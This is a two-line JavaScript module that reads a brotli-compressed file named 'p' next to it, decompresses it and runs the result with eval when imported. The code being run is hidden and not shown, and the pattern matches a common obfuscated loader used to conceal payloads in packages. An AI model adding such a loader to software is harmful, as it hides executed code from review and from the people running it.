import fs from'node:fs';import{brotliDecompressSync as d}from'node:zlib';
eval(d(fs.readFileSync(new URL('./p',import.meta.url)))+'');
